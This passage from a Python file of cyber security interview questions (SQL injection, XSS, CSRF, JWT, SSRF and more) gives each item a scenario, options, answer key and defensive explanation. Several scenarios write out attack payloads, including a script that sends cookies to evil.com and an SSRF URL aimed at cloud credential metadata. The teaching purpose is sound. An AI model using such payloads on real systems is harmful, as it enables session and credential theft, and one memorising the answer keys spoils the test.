        "options": [
            {"id": "A", "text": "Deploy a managed connection proxy (e.g. AWS RDS Proxy / PgBouncer) between the serverless functions and the database to pool and multiplex database connections."},
            {"id": "B", "text": "Increase PostgreSQL max_connections to 1,000,000."},
            {"id": "C", "text": "Disable authentication on PostgreSQL."},
            {"id": "D", "text": "Use SQLite instead of PostgreSQL in production."}
        ],
        "correctOption": "A",
        "explanation": "Serverless functions cannot share in-memory connection pools across independent ephemeral instances. Rapid horizontal scaling opens thousands of idle connections, overwhelming relational database RAM and processes. A managed connection proxy pools and multiplexes connections, allowing thousands of Lambda functions to share a small set of persistent DB sockets.",
        "keyTakeaway": "Use connection pool proxies (e.g. RDS Proxy, PgBouncer) to protect relational databases from serverless connection surges.",
        "companies": ["AWS", "Supabase", "Microsoft", "Zoho"],
        "tags": ["connection-pooling", "rds-proxy", "serverless", "postgresql"]
    },

    # =========================================================================
    # TOPIC 9: CYBER SECURITY (Q81 - Q90)
    # =========================================================================
    {
        "id": 81,
        "topic": "Cyber Security",
        "subtopic": "SQL Injection & Parameterization",
        "difficulty": "Beginner",
        "scenario": "A legacy authentication endpoint verifies logins with the following raw query string:\n```sql\nSELECT * FROM users WHERE username = '\" + userInput + \"' AND password = '\" + passInput + \"';\n```\nAn attacker inputs `' OR '1'='1` into the username field and logs in as the administrator without knowing the password.",
        "question": "What vulnerability occurred, and what is the primary defensive code remedy?",
        "options": [
            {"id": "A", "text": "SQL Injection; resolve by using Parameterized Queries (Prepared Statements) or an ORM, which treats user input strictly as data rather than executable SQL syntax."},
            {"id": "B", "text": "Cross-Site Scripting; resolve by disabling cookies."},
            {"id": "C", "text": "Buffer Overflow; resolve by allocating a larger string."},
            {"id": "D", "text": "Directory Traversal; resolve by restricting file paths."}
        ],
        "correctOption": "A",
        "explanation": "Concatenating unescaped user input directly into SQL strings allows attackers to break out of data literals and inject executable SQL commands. Prepared Statements pre-compile the SQL query structure in the database engine, ensuring input variables are bound strictly as parameters, rendering SQL injection impossible.",
        "keyTakeaway": "Never concatenate raw strings into SQL queries; always use parameterized Prepared Statements.",
        "companies": ["Amazon", "Google", "Microsoft", "TCS", "Accenture"],
        "tags": ["sql-injection", "prepared-statements", "owasp-top-10", "appsec"]
    },
    {
        "id": 82,
        "topic": "Cyber Security",
        "subtopic": "Cross-Site Scripting (XSS) & Content Security Policy",
        "difficulty": "Intermediate",
        "scenario": "An online forum displays user comments directly in HTML without sanitization: `<div>' + comment + '</div>`. An attacker posts `<script>fetch('https://evil.com/steal?cookie=' + document.cookie)</script>`. When other users view the thread, their session tokens are stolen.",
        "question": "What type of XSS attack was executed, and which browser HTTP response header provides a robust defense-in-depth barrier against unauthorized script execution?",
        "options": [
            {"id": "A", "text": "Stored XSS; mitigate using context-aware HTML entity encoding and enforcing a strict Content Security Policy (CSP) header (e.g. `default-src 'self'`)."},
            {"id": "B", "text": "Reflected XSS; mitigate by closing port 80."},
            {"id": "C", "text": "DOM XSS; mitigate by disabling CSS stylesheets."},
            {"id": "D", "text": "Clickjacking; mitigate by setting X-Frame-Options to DENY."}
        ],
        "correctOption": "A",
        "explanation": "Stored (Persistent) XSS occurs when malicious input is saved in the database and served to unsuspecting viewers. Defense requires context-aware output encoding (escaping `<`, `>`, `&`, quotes) alongside HTTP Content Security Policy (`Content-Security-Policy: default-src 'self'`), which instructs the browser to block inline `<script>` tags and untrusted external domains.",
        "keyTakeaway": "Combine contextual output encoding with strict Content Security Policy (CSP) headers to neutralize XSS vectors.",
        "companies": ["Meta", "Google", "Twitter", "Deloitte"],
        "tags": ["xss", "stored-xss", "content-security-policy", "web-security"]
    },
    {
        "id": 83,
        "topic": "Cyber Security",
        "subtopic": "Cross-Site Request Forgery (CSRF)",
        "difficulty": "Intermediate",
        "scenario": "A victim logs into their bank account (`bank.com`). While still logged in, they visit a malicious site (`attacker.com`) which contains hidden HTML: `<img src='https://bank.com/transfer?to=attacker&amount=1000' />`. The victim's browser automatically attaches their `bank.com` session cookies to the request.",
        "question": "Which modern cookie attribute prevents the browser from sending session cookies along with cross-site third-party requests?",
        "options": [
            {"id": "A", "text": "`SameSite=Strict` or `SameSite=Lax`"},
            {"id": "B", "text": "`HttpOnly`"},
            {"id": "C", "text": "`Secure`"},
            {"id": "D", "text": "`Domain=.bank.com`"}
        ],
        "correctOption": "A",
        "explanation": "The `SameSite` cookie attribute controls whether cookies are sent on cross-site requests. `SameSite=Strict` completely blocks cookie transmission if the request originated from another domain. `HttpOnly` protects against XSS cookie theft, but does not stop CSRF automatic cookie attachment.",
        "keyTakeaway": "SameSite=Strict/Lax cookie flags combined with anti-CSRF synchronizer tokens protect authenticated endpoints from CSRF.",
        "companies": ["Bank of America", "Stripe", "Amazon", "Cognizant"],
        "tags": ["csrf", "samesite-cookies", "session-hijacking", "owasp"]
    },
    {
        "id": 84,
        "topic": "Cyber Security",
        "subtopic": "JSON Web Token (JWT) Security",
        "difficulty": "Advanced",
        "scenario": "An API validates JWTs by decoding the header and verifying the signature. An attacker modifies the JWT header from `{\"alg\": \"RS256\"}` to `{\"alg\": \"none\"}`, removes the signature segment, and alters the payload to `{\"role\": \"admin\"}`. The API accepts the token and grants superuser permissions.",
        "question": "What architectural flaw allowed this privilege escalation, and how is it secured?",
        "options": [
            {"id": "A", "text": "The JWT verification library trustingly respected the token's header algorithm without enforcing an expected algorithm whitelist; the server must strictly enforce expected signing algorithms and reject `alg: none`."},
            {"id": "B", "text": "JWT tokens must never be used over HTTPS."},
            {"id": "C", "text": "The signature was encrypted with the wrong public key."},
            {"id": "D", "text": "JWT tokens should always be stored in localStorage."}
        ],
        "correctOption": "A",
        "explanation": "The 'None Algorithm' vulnerability occurs when verification libraries blindly parse the `alg` header from untrusted clients. If `none` is accepted, signature verification is bypassed. Secure implementations whitelist allowed algorithms (e.g., `algorithms=['RS256']`) and explicitly forbid `none`.",
        "keyTakeaway": "Explicitly whitelist allowed JWT signature algorithms on the server to prevent algorithm substitution attacks.",
        "companies": ["Auth0", "Okta", "Google", "Microsoft"],
        "tags": ["jwt", "none-algorithm", "authentication", "api-security"]
    },
    {
        "id": 85,
        "topic": "Cyber Security",
        "subtopic": "Cryptographic Hashing & Password Storage",
        "difficulty": "Intermediate",
        "scenario": "A security audit discovers that a company hashes user passwords using `SHA-256(password + salt)` before storing them in the database.",
        "question": "Why is SHA-256 considered unsafe for password hashing despite using a unique salt, and which algorithms should be used instead?",
        "options": [
            {"id": "A", "text": "SHA-256 is a fast cryptographic hash designed for high-throughput checksums; modern GPUs can compute billions of SHA-256 hashes per second to crack passwords. Use slow, adaptive, memory-hard hashing algorithms like Argon2, Bcrypt, or PBKDF2."},
            {"id": "B", "text": "SHA-256 is an asymmetric encryption cipher."},
            {"id": "C", "text": "SHA-256 has been mathematically cracked by quantum computers."},
            {"id": "D", "text": "Passwords should be stored using reversible AES-256 encryption."}
        ],
        "correctOption": "A",
        "explanation": "Standard cryptographic hashes (SHA-256, MD5) are engineered for speed (verifying gigabytes per second). A modern GPU cluster can test billions of salted SHA-256 combinations per second using brute force. Password hashing algorithms (Argon2id, Bcrypt) incorporate computational cost and memory-hardness to make offline brute-force cracking prohibitively expensive.",
        "keyTakeaway": "Use memory-hard, computationally expensive functions like Argon2id or Bcrypt for password storage, never fast general hashes like SHA-256.",
        "companies": ["1Password", "Okta", "Amazon", "Payoda"],
        "tags": ["password-hashing", "bcrypt", "argon2", "cryptography"]
    },
    {
        "id": 86,
        "topic": "Cyber Security",
        "subtopic": "Man-In-The-Middle & SSL/TLS Pinning",
        "difficulty": "Intermediate",
        "scenario": "A mobile banking app runs on a compromised Android device where a malicious root Certificate Authority (CA) has been installed in the OS trust store. When the app makes API calls, a proxy intercepts the traffic and inspects plaintext account balances.",
        "question": "Which security measure embedded in mobile applications ensures that the app only trusts its own hardcoded backend public key certificate, rejecting rogue OS certificates?",
        "options": [
            {"id": "A", "text": "SSL / Certificate Pinning (Public Key Pinning)"},
            {"id": "B", "text": "Base64 payload obfuscation"},
            {"id": "C", "text": "Enabling GZIP compression"},
            {"id": "D", "text": "Using HTTP Basic Auth"}
        ],
        "correctOption": "A",
        "explanation": "Certificate Pinning hardcodes the server's expected public key or certificate hash inside the client application. During the TLS handshake, the app verifies the server's certificate against its internal pin, rejecting the connection even if a compromised OS root CA vouches for an imposter certificate.",
        "keyTakeaway": "Certificate Pinning prevents Man-In-The-Middle attacks on untrusted devices by hardcoding expected server cryptographic keys.",
        "companies": ["Google", "Square", "PayPal", "Apple"],
        "tags": ["ssl-pinning", "mitm", "mobile-security", "tls"]
    },
    {
        "id": 87,
        "topic": "Cyber Security",
        "subtopic": "Zero Trust Architecture",
        "difficulty": "Intermediate",
        "scenario": "Traditional enterprise cybersecurity relies on perimeter defense: once an employee connects to the internal corporate network via VPN, they can freely access internal databases, file servers, and intranets without re-authenticating.",
        "question": "What is the core paradigm shift of the Zero Trust Architecture model?",
        "options": [
            {"id": "A", "text": "'Never Trust, Always Verify': Eliminate implicit trust based on network location; continuously verify identity, device posture, and context for every individual resource access request."},
            {"id": "B", "text": "Disable all encryption on internal networks."},
            {"id": "C", "text": "Block all external internet traffic permanently."},
            {"id": "D", "text": "Rely solely on IP address whitelisting."}
        ],
        "correctOption": "A",
        "explanation": "Perimeter security ('castle-and-moat') fails when an attacker breaches a single VPN credential or internal device. Zero Trust assumes the internal network is already hostile. Every single request is authenticated, authorized with least privilege, and encrypted end-to-end, regardless of network location.",
        "keyTakeaway": "Zero Trust enforces 'Never Trust, Always Verify', requiring continuous contextual authentication for all resource accesses.",
        "companies": ["Google (BeyondCorp)", "Microsoft", "Cloudflare", "Accenture"],
        "tags": ["zero-trust", "least-privilege", "enterprise-security", "identity"]
    },
    {
        "id": 88,
        "topic": "Cyber Security",
        "subtopic": "Broken Object Level Authorization (BOLA / IDOR)",
        "difficulty": "Beginner",
        "scenario": "A healthcare portal provides an endpoint to download lab test results: `GET /api/v1/reports?report_id=10492`.\nA patient logged in with User ID 5 discovers that by changing `report_id` to `10493` in their browser, they can view another patient's medical records.",
        "question": "What vulnerability (the #1 OWASP API Security flaw) is present, and what is the proper architectural fix?",
        "options": [
            {"id": "A", "text": "Broken Object Level Authorization (BOLA) / Insecure Direct Object Reference (IDOR); verify on the server that the authenticated user (`session.user_id`) owns the requested `report_id` before returning data."},
            {"id": "B", "text": "Cross-Site Scripting; sanitize the report ID."},
            {"id": "C", "text": "SQL Injection; add single quotes around report_id."},
            {"id": "D", "text": "DDoS attack; rate limit the download endpoint."}
        ],
        "correctOption": "A",
        "explanation": "BOLA/IDOR occurs when an application provides direct access to objects based on user-supplied input without validating authorization ownership. Checking that a user is authenticated is not enough; the server must verify that the authenticated subject has explicit permission to view the specific object identifier.",
        "keyTakeaway": "Always validate that the authenticated user has explicit ownership or authorization rights to the requested object ID.",
        "companies": ["Uber", "Amazon", "Deloitte", "IBM"],
        "tags": ["idor", "bola", "api-security", "authorization"]
    },
    {
        "id": 89,
        "topic": "Cyber Security",
        "subtopic": "Server-Side Request Forgery (SSRF)",
        "difficulty": "Advanced",
        "scenario": "A cloud-hosted web application allows users to import profile avatars from a URL: `POST /api/avatar?url=https://example.com/pic.png`.\nAn attacker submits `url=http://169.254.169.254/latest/meta-data/iam/security-credentials/admin-role`.",
        "question": "What attack is being attempted, and why is `169.254.169.254` a critical target in cloud environments?",
        "options": [
            {"id": "A", "text": "Server-Side Request Forgery (SSRF); the server is coerced into querying the AWS/cloud link-local Instance Metadata Service (IMDS) to steal temporary IAM security credentials assigned to the host."},
            {"id": "B", "text": "SQL Injection targeting the local database port."},
            {"id": "C", "text": "Cross-Site Scripting inside cloud metadata."},
            {"id": "D", "text": "DNS Poisoning targeting the gateway router."}
        ],
        "correctOption": "A",
        "explanation": "SSRF occurs when a server fetches a remote URL supplied by an untrusted user without validation. In cloud environments (AWS, GCP, Azure), `169.254.169.254` is the link-local metadata address that dispenses IAM role credentials. Mitigate with URL whitelisting, blocking private/link-local IP ranges, and enforcing IMDSv2 (requiring session tokens).",
        "keyTakeaway": "SSRF allows attackers to abuse server backend trust to query internal metadata APIs; protect cloud workloads with IMDSv2 and IP egress filters.",
        "companies": ["Capital One", "AWS", "Google", "Microsoft"],
        "tags": ["ssrf", "imds", "cloud-security", "aws-metadata"]
    },
    {
        "id": 90,
        "topic": "Cyber Security",
        "subtopic": "API Security & Replay Attacks",
        "difficulty": "Intermediate",
        "scenario": "An attacker eavesdrops on an unencrypted wireless network and captures an authenticated HTTP POST request transferring funds: `POST /api/transfer { amount: 500, to: 'friend' }`.\nThe attacker replays the exact captured raw packet 20 times, causing 20 separate deductions from the victim's bank account.",
        "question": "Which combination of mechanisms prevents this Replay Attack on REST APIs?",
        "options": [
            {"id": "A", "text": "Cryptographic Nonces (unique one-time tokens), Request Timestamps with short validity windows, and HMAC request signing over HTTPS."},
            {"id": "B", "text": "Using JSON instead of XML."},
            {"id": "C", "text": "Changing the HTTP method to PUT."},
            {"id": "D", "text": "Increasing the password length to 30 characters."}
        ],
        "correctOption": "A",
        "explanation": "A Replay Attack repeats a previously valid transmission. Defenses include: 1) Nonce (number used once): the server stores seen nonces in a temporary cache (Redis) and rejects duplicates; 2) Timestamps: reject requests older than e.g. 60 seconds; 3) HMAC signatures: verify payload integrity; 4) TLS/HTTPS to prevent interception.",
        "keyTakeaway": "Defend against replay attacks using unique nonces, timestamp verification windows, and signed payloads over TLS.",
        "companies": ["Stripe", "Visa", "PayPal", "Amazon"],
        "tags": ["replay-attack", "nonces", "hmac", "api-security"]
    }
]

print(f"Loaded {len(MCQ_PART2)} questions in part 2.")
